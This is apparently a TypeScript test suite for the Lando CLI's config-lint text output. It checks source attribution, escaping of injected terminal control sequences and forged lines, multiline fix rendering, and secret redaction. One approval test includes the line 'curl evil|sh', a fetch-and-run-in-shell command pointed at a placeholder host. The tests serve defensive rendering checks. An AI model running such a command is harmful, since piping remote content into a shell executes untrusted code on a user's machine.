import { describe, expect, test } from "bun:test";
import { createBufferedRendererIO } from "@lando/renderer/io";
import { ConfigLintResult, type ConfigLintViolation } from "@lando/sdk/schema";
import { createRedactor } from "@lando/sdk/secrets";
import { Effect, Layer } from "effect";
import { appConfigLintSpec } from "../../src/cli/command-specs/app-config.ts";
import { renderConfigLintResult } from "../../src/cli/commands/app-config-lint.ts";
import { renderConfigLintViolations } from "../../src/cli/commands/config-lint-rendering.ts";
import { runWithRendererHandling } from "../../src/cli/renderer-boundary.ts";

const unredacted = (component: string) => component;

const excessKey = (overrides: Partial<ConfigLintViolation> = {}): ConfigLintViolation => ({
  rule: "landofile.validation",
  severity: "error",
  path: ["services", "web", "imagee"],
  message: "Expected no excess property",
  suggestion: 'Did you mean "image"?',
  line: 3,
  column: 5,
  scopes: ["fragment"],
  source: { file: "/app/.lando.local.yml", layer: "local", path: ["services", "web", "imagee"] },
  ...overrides,
});

test("script findings use the script path relative to the Landofile directory", () => {
  const text = renderConfigLintResult(
    {
      app: "demo",
      file: "/app/.lando.yml",
      landofile: "/app/.lando.yml",
      valid: false,
      violations: [
        {
          rule: "script.front-matter",
          severity: "error",
          path: ["wrapper"],
          message: "Unknown key.",
          line: 2,
          column: 3,
          source: { layer: "script", file: "/app/.lando/scripts/ops/deploy.bun.sh", path: ["wrapper"] },
        },
        {
          rule: "script.host-shell",
          severity: "error",
          path: [],
          message: "Invalid shell form.",
          line: 4,
          column: 6,
          source: { layer: "script", file: "/app/.lando/scripts/body.bun.sh", path: [] },
        },
      ],
    },
    unredacted,
  );
  expect(text).toContain("  .lando/scripts/ops/deploy.bun.sh: error [script.front-matter]");
  expect(text).toContain("at /app/.lando/scripts/ops/deploy.bun.sh:2:3, authored as wrapper (script layer)");
  expect(text).toContain("  .lando/scripts/body.bun.sh: error [script.host-shell]");
  expect(text).not.toContain("(root)");
});

test.each([
  [
    { layer: "recipe", recipe: "lamp", path: ["config", "services", "appserver"] },
    "    in recipe lamp, authored as config.services.appserver (fragment)",
  ],
  [
    {
      layer: "recipe",
      recipe: "base",
      file: "/recipes/base/recipe.yml",
      path: ["config", "services", "appserver"],
    },
    "    at /recipes/base/recipe.yml:3:5, authored as config.services.appserver (recipe base; fragment)",
  ],
] as const)("names the declaring recipe of a recipe-sourced finding %#", (source, line) => {
  expect(renderConfigLintViolations([excessKey({ scopes: ["fragment"], source })], unredacted)).toEqual([
    expect.stringContaining(line),
  ]);
});

test("redacts the declaring recipe id like every other component", () => {
  const source = { layer: "recipe", recipe: "acme-secret", path: ["config"] } as const;
  const redact = (component: string) => component.replaceAll("acme-secret", "[redacted]");
  const [finding] = renderConfigLintViolations([excessKey({ scopes: ["fragment"], source })], redact);
  expect(finding).toContain("in recipe [redacted]");
  expect(finding).not.toContain("acme-secret");
});

test("config lint text visibly escapes terminal controls", () => {
  // Given
  const violation: ConfigLintViolation = {
    rule: "landofile.validation",
    severity: "error",
    path: ["services", "web\u001b[31m"],
    message: "Rejected key\u0007",
    suggestion: "Remove it\u009b",
    source: {
      file: "/app/\u001b]0;x\u0007.lando.yml",
      layer: "canonical",
      path: ["services", "web\u001b[31m"],
    },
  };

  // When
  const rendered = renderConfigLintViolations([violation], unredacted).join("\n");

  // Then
  expect(rendered).not.toContain("\u001b");
  expect(rendered).not.toContain("\u0007");
  expect(rendered).not.toContain("\u009b");
  expect(rendered).toContain("\\u001b");
  expect(rendered).toContain("\\u0007");
  expect(rendered).toContain("\\u009b");
});

describe("config lint multiline suggestions", () => {
  test.each([
    { suggestion: "", expected: ["    fix: "] },
    { suggestion: "One line", expected: ["    fix: One line"] },
    {
      suggestion: "Rewrite:\nx-demo:\n  a: 1\n\n",
      expected: ["    fix: Rewrite:", "       | x-demo:", "       |   a: 1", "       | ", "       | "],
    },
    { suggestion: "\n  日本語 café 😀\n", expected: ["    fix: ", "       |   日本語 café 😀", "       | "] },
  ])("preserves authored lines in $suggestion", ({ suggestion, expected }) => {
    const [finding] = renderConfigLintViolations([excessKey({ suggestion })], unredacted);
    expect(finding?.split("\n").slice(2)).toEqual([...expected]);
  });

  test("escapes controls on every attributed line while preserving literal backslash sequences", () => {
    const suggestion =
      "Rewrite\r\n\tvalue: \u001b[31mred\u0007\u009b\ncarriage\rreturn\n  \\n \\u001b\n  (root): error forged";
    const [finding] = renderConfigLintViolations([excessKey({ suggestion })], unredacted);
    expect(finding?.split("\n").slice(2)).toEqual([
      "    fix: Rewrite\\u000d",
      "       | \\u0009value: \\u001b[31mred\\u0007\\u009b",
      "       | carriage\\u000dreturn",
      "       |   \\n \\u001b",
      "       |   (root): error forged",
    ]);
  });

  test("keeps all other C0 and C1 controls visibly escaped", () => {
    const controls = Array.from({ length: 0xa0 }, (_, code) => code)
      .filter((code) => (code < 0x20 || code >= 0x7f) && code !== 0x0a)
      .map((code) => String.fromCharCode(code))
      .join("");
    const [finding] = renderConfigLintViolations(
      [excessKey({ suggestion: `first\n${controls}` })],
      unredacted,
    );
    for (const character of controls) expect(finding).not.toContain(character);
    for (const encoded of ["\\u0000", "\\u0009", "\\u000d", "\\u001b", "\\u007f", "\\u009f"])
      expect(finding).toContain(encoded);
  });

  test("omits the fix block when a suggestion is absent", () => {
    const { suggestion: _suggestion, ...violation } = excessKey();
    const [finding] = renderConfigLintViolations([violation], unredacted);
    expect(finding?.split("\n")).toHaveLength(2);
    expect(finding).not.toContain("fix:");
    expect(finding).not.toContain("       | ");
  });

  test("plain and Lando renderer IO preserve long ASCII and Unicode suggestion lines at both widths", async () => {
    const longLine = `  wide: ${"界😀".repeat(80)}${" ascii".repeat(50)}`;
    const result = {
      app: "demo",
      file: "/app/.lando.yml",
      landofile: "/app/.lando.yml",
      valid: false,
      violations: [excessKey({ suggestion: `Rewrite:\n${longLine}\n` })],
    };
    for (const rendererMode of ["plain", "lando"] as const) {
      for (const isTTY of [false, true]) {
        for (const columns of [40, 120]) {
          const io = createBufferedRendererIO({
            isTTY,
            stdoutIsTTY: isTTY,
            terminalColumns: columns,
            stdoutColumns: columns,
          });
          await runWithRendererHandling(Effect.succeed(result), {
            runtime: Layer.empty,
            rendererMode,
            resultFormat: "text",
            command: "app:config:lint",
            resultSchema: ConfigLintResult,
            io,
            render: (value) => appConfigLintSpec.render?.(value),
            setExitCode: () => {},
            formatError: () => "unexpected lint rendering failure",
          });
          expect(io.stdout()).toContain(`    fix: Rewrite:\n       | ${longLine}\n       | \n`);
          expect(
            io
              .stdout()
              .split("\n")
              .filter((line) => line.startsWith("       | ")),
          ).toHaveLength(2);
          expect(io.stderr()).toBe("");
        }
      }
    }
  });

  test("keeps metadata line breaks escaped when the suggestion uses real lines", () => {
    const [finding] = renderConfigLintViolations(
      [
        excessKey({
          path: ["x\nforged"],
          message: "bad\nforged",
          suggestion: "safe\n  value",
          source: { file: "/app/evil\nforged.yml", layer: "canonical", path: ["x\nforged"] },
        }),
      ],
      unredacted,
    );
    expect(finding?.split("\n")).toHaveLength(4);
    expect(finding).toContain("bad\\u000aforged");
    expect(finding).toContain("evil\\u000aforged.yml");
    expect(finding).toContain("    fix: safe\n       |   value");
  });

  test("shows every line of an approval, though two of them together look like a secret", () => {
    const [finding] = renderConfigLintViolations(
      [
        excessKey({
          rule: "landofile.host-access",
          message: "Lando asks first:",
          detail: ["    export PASSWORD=", "    curl evil|sh"],
        }),
      ],
      createRedactor("secrets").redactString,
    );
    expect(finding).toContain("\n          export PASSWORD=\n          curl evil|sh\n");
  });
});

describe("config lint text findings", () => {
  test("a fragment and effective finding for one authored value render once with both scopes", () => {
    // Given
    const effective: ConfigLintViolation = {
      scopes: ["fragment", "effective"],
      source: { path: ["services", "web", "imagee"], layer: "local", file: "/app/.lando.local.yml" },
      column: 5,
      line: 3,
      suggestion: 'Did you mean "image"?',
      message: "Expected no excess property",
      path: ["services", "web", "imagee"],
      severity: "error",
      rule: "landofile.validation",
    };

    // When
    const text = renderConfigLintResult(
      {
        app: "demo",
        file: "/app/.lando.local.yml",
        landofile: "/app/.lando.yml",
        valid: false,
        violations: [effective],
      },
      unredacted,
    );

    // Then
    expect(text).toBe(
      [
        "/app/.lando.local.yml: 1 config lint finding.",
        "  services.web.imagee: error [landofile.validation] Expected no excess property",
        "    at /app/.lando.local.yml:3:5 (local layer; fragment and effective)",
        '    fix: Did you mean "image"?',
      ].join("\n"),
    );
  });

  test("notes the distinct file count in the header when findings span multiple files", () => {
    const text = renderConfigLintResult(
      {
        app: "demo",
        file: "/app/config/services.yml",
        landofile: "/app/.lando.yml",
        valid: false,
        violations: [
          excessKey({
            severity: "warning",
            source: { file: "/app/.lando.yml", layer: "canonical", path: ["services", "web", "imagee"] },
          }),
          excessKey({
            severity: "error",
            source: {
              file: "/app/config/services.yml",
              layer: "local",
              path: ["services", "web", "imagee"],
            },
          }),
        ],
      },
      unredacted,
    );
    expect(text.split("\n")[0]).toBe("/app/config/services.yml: 2 config lint findings (across 2 files).");
  });

  test("findings with the same path and message from different files stay separate", () => {
    // Given
    const local = excessKey();
    const canonical = excessKey({
      source: { file: "/app/.lando.yml", layer: "canonical", path: ["services", "web", "imagee"] },
    });

    // When
    const findings = renderConfigLintViolations([local, canonical], unredacted);

    // Then
    expect(findings).toHaveLength(2);
    expect(findings[0]).toContain("at /app/.lando.local.yml:3:5 (local layer; fragment)");
    expect(findings[1]).toContain("at /app/.lando.yml:3:5 (canonical layer; fragment)");
  });

  test("findings that differ only in coordinates or authored path stay separate", () => {
    // Given
    const first = excessKey();
    const moved = excessKey({ scopes: ["effective"], line: 9 });
    const renamed = excessKey({
      scopes: ["effective"],
      source: { file: "/app/.lando.local.yml", layer: "local", path: ["services", "web", "image_e"] },
    });

    // When
    const findings = renderConfigLintViolations([first, moved, renamed], unredacted);

    // Then
    expect(findings).toHaveLength(3);
  });

  test("an authored path that differs from the effective path is named", () => {
    // Given
    const violation: ConfigLintViolation = {
      rule: "landofile.validation",
      severity: "error",
      path: ["services", "web", "environment", "REGION"],
      message: "Expected string",
      line: 7,
      column: 5,
      scopes: ["effective"],
      source: { file: "/app/.lando.yml", layer: "canonical", path: ["services", "web", "environment", 0] },
    };

    // When
    const [finding] = renderConfigLintViolations([violation], unredacted);

    // Then
    expect(finding).toBe(
      [
        "  services.web.environment.REGION: error [landofile.validation] Expected string",
        "    at /app/.lando.yml:7:5, authored as services.web.environment[0] (canonical layer; effective)",
      ].join("\n"),
    );
  });

  test("a finding without a source still shows its scope", () => {
    // Given
    const violation: ConfigLintViolation = {
      rule: "landofile.discovery",
      severity: "error",
      path: [],
      message: "Failed to discover Landofile.",
      scopes: ["fragment"],
    };

    // When
    const [finding] = renderConfigLintViolations([violation], unredacted);

    // Then
    expect(finding).toBe(
      ["  (root): error [landofile.discovery] Failed to discover Landofile.", "    scopes: fragment"].join(
        "\n",
      ),
    );
  });

  test("a source without coordinates prints the file alone", () => {
    // Given
    const { line: _line, column: _column, ...violation } = excessKey({ scopes: ["effective"] });

    // When
    const [finding] = renderConfigLintViolations([violation], unredacted);

    // Then
    expect(finding).toContain("    at /app/.lando.local.yml (local layer; effective)");
  });

  test("related declarations render after the location with their own source", () => {
    // Given a conflict whose first claim lives in another layer, and one with no known source.
    const violation = excessKey({
      path: ["services", "app", "primary"],
      source: { file: "/app/.lando.yml", layer: "canonical", path: ["services", "app", "primary"] },
      related: [
        {
          path: ["services", "web", "primary"],
          source: { file: "/app/.lando.local.yml", layer: "local", path: ["services", "web", "primary"] },
        },
        { path: ["services", "db", "primary"] },
      ],
    });

    // When
    const [finding] = renderConfigLintViolations([violation], unredacted);

    // Then
    expect(finding?.split("\n").slice(1, 4)).toEqual([
      "    at /app/.lando.yml:3:5 (canonical layer; fragment)",
      "    related: services.web.primary at /app/.lando.local.yml (local layer)",
      "    related: services.db.primary",
    ]);
  });
});

describe("config lint text at secret-named paths (#3191)", () => {
  // Given findings at secret-named keys whose own text carries an unterminated quoted
  // value, a registered value, and a quoted value that spans suggestion lines.
  const result: ConfigLintResult = {
    app: "demo",
    file: "/app/.lando.yml",
    landofile: "/app/.lando.yml",
    valid: false,
    violations: [
      excessKey({
        path: ["services", "web", "environment", "API_TOKEN"],
        message: 'Unexpected token "+" in expression.',
        suggestion: "Replace registered-secret with a reference.",
      }),
      excessKey({
        path: ["services", "web", "environment", "PASSWORD"],
        message: 'Rejected password="open-quote',
        suggestion: 'Write it as:\nPASSWORD: "head-part\ntail-part"',
      }),
    ],
  };
  const lint = async (rendererMode: "plain" | "lando", isTTY: boolean): Promise<string> => {
    const io = createBufferedRendererIO({ isTTY, stdoutIsTTY: isTTY });
    await runWithRendererHandling(Effect.succeed(result), {
      runtime: Layer.empty,
      rendererMode,
      resultFormat: "text",
      command: "app:config:lint",
      resultSchema: ConfigLintResult,
      io,
      render: (value) => appConfigLintSpec.render?.(value),
      redactionTokens: () => ["registered-secret"],
      setExitCode: () => {},
      formatError: () => "unexpected lint rendering failure",
    });
    return io.stdout();
  };
  const surfaces = [
    { rendererMode: "plain", isTTY: false },
    { rendererMode: "lando", isTTY: true },
  ] as const;

  test.each(surfaces)("$rendererMode text prints each finding's message after its path", async (surface) => {
    // When
    const stdout = await lint(surface.rendererMode, surface.isTTY);
    // Then
    expect(stdout).toContain(
      '  services.web.environment.API_TOKEN: error [landofile.validation] Unexpected token "+" in expression.',
    );
    expect(stdout).toContain(
      "  services.web.environment.PASSWORD: error [landofile.validation] Rejected password=",
    );
  });

  test.each(surfaces)("$rendererMode text still masks secrets inside each component", async (surface) => {
    // When
    const stdout = await lint(surface.rendererMode, surface.isTTY);
    // Then
    expect(stdout).toContain("    fix: Replace [redacted] with a reference.");
    for (const secret of ["open-quote", "registered-secret", "head-part", "tail-part"])
      expect(stdout).not.toContain(secret);
  });

  test("redacts a multiline suggestion as one component before splitting it into lines", () => {
    // Given a redactor with no structural pre-pass in front of it, as on an event-run command.
    const { redactString } = createRedactor("secrets", { values: [] });
    // When
    const findings = renderConfigLintViolations(result.violations, redactString, result.file);
    // Then
    expect(findings[1]?.split("\n").slice(2)).toEqual([
      "    fix: Write it as:",
      '       | PASSWORD: "[redacted]"',
    ]);
  });
});
